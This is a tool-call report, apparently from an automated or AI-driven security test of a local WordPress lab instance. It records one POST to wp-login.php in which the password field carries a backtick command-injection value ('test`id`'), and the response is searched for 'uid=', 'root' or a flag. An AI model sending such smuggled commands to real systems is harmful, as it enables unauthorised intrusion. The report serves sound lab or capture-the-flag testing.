# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-9
- **Identifier**: cmdi_test_wp_login_pwd_param
- **Call ID**: 3EMTcTipUUoOuisKtIg125PfbGF

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: wordpress_test_cookie=WP+Cookie+check'
https: auto
keyword: uid=
method: POST
post-params: log=admin&pwd=test%60id%60&wp-submit=Acceder&redirect_to=http%3A%2F%2F127.0.0.1%3A32798%2Fwp-admin%2F&testcookie=1
redirect-times: 0
regexp-match: uid=|root|www-data|flag\{
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32798/wp-login.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32798/wp-login.php)
[info] request packet (430 bytes):
POST /wp-login.php HTTP/1.1
Host: 127.0.0.1:32798
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: wordpress_test_cookie=WP+Cookie+check
Content-Type: application/x-www-form-urlencoded
Content-Length: 130

log=admin&pwd=test%2560id%2560&wp-submit=Acceder&redirect_to=http%253A%252F%252F127.0.0.1%253A32798%252Fwp-admin%252F&testcookie=1
[info] remote 127.0.0.1:32798 is open
[info] dns: 168ns, connect: 515.215µs, server: 36.190307ms, total: 38.127779ms
[info] response: HTTP/1.1 200 OK (body size: 6830)
[info] request packet [size:430] saved to /home/djx/yakit-projects/temp/http-request-2658333395.txt
[info] response packet [size:7214] saved to /home/djx/yakit-projects/temp/http-response-3687620657.txt
[info] response packet too large (7214 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: uid=
[info] searching regexp pattern: uid=|root|www-data|flag\{
``````````

## STDERR

(empty)
